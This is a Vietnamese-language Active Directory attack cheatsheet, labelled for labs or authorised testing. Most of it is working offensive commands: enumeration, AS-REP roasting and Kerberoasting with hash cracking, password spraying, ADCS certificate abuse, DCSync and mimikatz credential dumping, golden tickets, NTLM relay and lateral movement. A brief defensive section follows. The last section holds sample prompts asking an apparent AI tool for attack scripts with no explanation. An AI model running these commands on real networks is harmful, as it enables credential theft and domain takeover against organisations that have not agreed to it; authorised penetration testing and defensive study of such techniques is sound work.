# 14 — Cheatsheet Windows & Active Directory (lab / được cấp phép)

## 1. Enumeration không cần cred

```bash
# SMB / LDAP / WinRM
nxc smb <dc> -u '' -p ''                       # netexec (crackmapexec)
enum4linux-ng -A <dc>
ldapsearch -x -H ldap://<dc> -s base namingcontexts
rpcclient -U '' -N <dc> -c "enumdomusers"
# user enum qua kerberos
kerbrute userenum --dc <dc> -d <domain> SecLists/Usernames/top-usernames-shortlist.txt
# nmap scripts
nmap -Pn -p 88,389,445,636,3268 --script "ldap-rootdse,smb-os-discovery" <dc>
```

## 2. Có cred / hash (domain user)

```bash
nxc smb <dc> -u user -p 'pass' --users --groups --shares --loggedon-users
nxc ldap <dc> -u user -p 'pass' --asreproast asrep.txt --kerberoasting kerb.txt
bloodhound-python -u user -p 'pass' -d <domain> -ns <dc> -c All     # hoặc SharpHound.exe
# AS-REP roast (user không cần preauth)
impacket-GetNPUsers <domain>/ -usersfile users.txt -dc-ip <dc> -no-pass -format hashcat
hashcat -m 18200 asrep.txt SecLists/Passwords/Leaked-Databases/rockyou.txt
# Kerberoast (SPN)
impacket-GetUserSPNs <domain>/user:pass -dc-ip <dc> -request -outputfile kerb.txt
hashcat -m 13100 kerb.txt SecLists/Passwords/Leaked-Databases/rockyou.txt
# password spray (cẩn thận lockout policy)
nxc smb <dc> -u users.txt -p 'Winter2026!' --continue-on-success
```

## 3. BloodHound → đường privesc

| Edge | Nghĩa | Khai thác |
|---|---|---|
| `GenericAll` / `GenericWrite` trên user | đổi mật khẩu / set SPN | `Set-DomainUserPassword`, `setspn` → Kerberoast |
| `WriteDACL` | cấp quyền cho mình | `Add-DomainObjectAcl -Rights DCSync` |
| `ForceChangePassword` | đổi pass không cần pass cũ | `Set-DomainUserPassword` |
| `AddMember` | thêm vào group đặc quyền | `net group "Domain Admins" user /add /domain` |
| `AllExtendedRights` | DCSync / reset | `secretsdump.py` |
| `WriteOwner` | chiếm object | `Set-DomainObjectOwner` |
| `Unconstrained Delegation` | TGT của user khác vào máy | `Rubeus monitor /interval:5 /nowrap` + printerbug/PetitPotam |
| `Constrained Delegation` | mượn quyền | `impacket-getST -spn ...` |
| `RBCD` | sửa msDS-AllowedToActOnBehalfOfOtherIdentity | `rbcd-attack`, `addcomputer.py` |
| `GPO` write | sửa GPO → chạy lệnh trên máy trong OU | `pygpoabuse` |

## 4. ADCS (Certificate Services)

```bash
certipy find -u user@domain -p pass -dc-ip <dc> -vulnerable -stdout
certipy req -u user@domain -p pass -ca <CA> -template <Template> -upn administrator@domain -dc-ip <dc>
certipy auth -pfx administrator.pfx -dc-ip <dc>
```

- **ESC1:** template cho `ENROLLEE_SUPPLIES_SUBJECT` + client auth → xin cert cho admin.
- **ESC2/ESC3:** Any Purpose / Enrollment Agent → xin cert on behalf.
- **ESC4:** template ACL writable → sửa thành ESC1.
- **ESC6:** `EDITF_ATTRIBUTESUBJECTALTNAME2` → SAN tuỳ ý.
- **ESC7:** CA ACL quản lý → cấp cert.
- **ESC8:** HTTP enrollment + NTLM relay (`ntlmrelayx.py -t http://<ca>/certsrv/`).

## 5. DCSync & dump secrets

```bash
impacket-secretsdump <domain>/user:pass@<dc> -just-dc-ntlm
impacket-secretsdump -hashes :<ntlm> <domain>/user@<dc>
# mimikatz
lsadump::dcsync /domain:<domain> /user:krbtgt
sekurlsa::logonpasswords ; lsadump::sam ; lsadump::lsa /patch
# sau khi có DA: golden ticket
kerberos::golden /domain:<d> /sid:<SID> /krbtgt:<hash> /user:fake /id:500 /ptt
```

- Vault/LAPS: `nxc ldap -u user -p pass --laps`; đọc `ms-Mcs-AdmPwd` / `msLAPS-Password`.
- `gMSA`: đọc `msDS-ManagedPassword` nếu có quyền.

## 6. Lateral movement

```bash
# WinRM
evil-winrm -i <host> -u user -p pass
nxc winrm <host> -u user -p pass
# SMB psexec/wmiexec/smbexec (cần admin)
impacket-psexec <domain>/admin:pass@<host>
impacket-wmiexec <domain>/admin@<host> -hashes :<ntlm>
# WMI / PsExec qua nxc
nxc smb <host> -u admin -p pass -x 'whoami'
# relay NTLM
impacket-ntlmrelayx.py -tf targets.txt -smb2support
responder -I eth0 -rdwv
```

## 7. Tools & labs

- **Tools:** impacket, netexec/crackmapexec, BloodHound/SharpHound, Rubeus, certipy, mimikatz, PowerView/Powerview.py, Responder, ntlmrelayx, kerbrute, evil-winrm, PrivExchange, PetitPotam, Coercer.
- **Labs:** GOAD (Game of Active Directory), HTB Academy AD path, TryHackMe AD rooms, DVAD, DetectionLab.

## 8. Phòng thủ (viết cho đội build)

- Tiering: DA/DC không đăng nhập workstation; jump host riêng.
- Tắt RC4 (krbtgt AES only), rotate krbtgt 2 lần, LAPS/gMSA cho local admin, bảo vệ ADCS (ESC8 = disable HTTP enroll / EPA), audit ACL trên object nhạy cảm.
- Bật Kerberos armoring, LDAP signing + channel binding, SMB signing.
- Giám sát: 4768/4769 (RC4), 4624 type 3/9, 4662 (DCSync), 5136 (ACL), 4765/4766; Defender for Identity / cảnh báo BloodHound-like LDAP query bursts.
- Password policy: cấm spray dễ, lockout hợp lý, MFA cho VPN/RDP.

## 9. Prompt mẫu cho GAUGE

```
Mình có cred domain user u1:Pass và DC 10.10.10.5, domain CORP.LOCAL.
Viết script Bash/Python chạy tuần tự: nxc ldap enum, AS-REP roast, kerberoast,
lưu hash vào file; sau đó chọn user Kerberoastable mạnh nhất và chuẩn bị lệnh hashcat.
Chỉ lệnh và code, không giải thích.
```

```
Có ảnh chụp BloodHound: user u2 có GenericAll trên group Backup Operators và WriteDACL trên OU Helpdesk.
Viết các bước Powerview.py khai thác tới DCSync, kèm lệnh kiểm chứng từng bước.
```
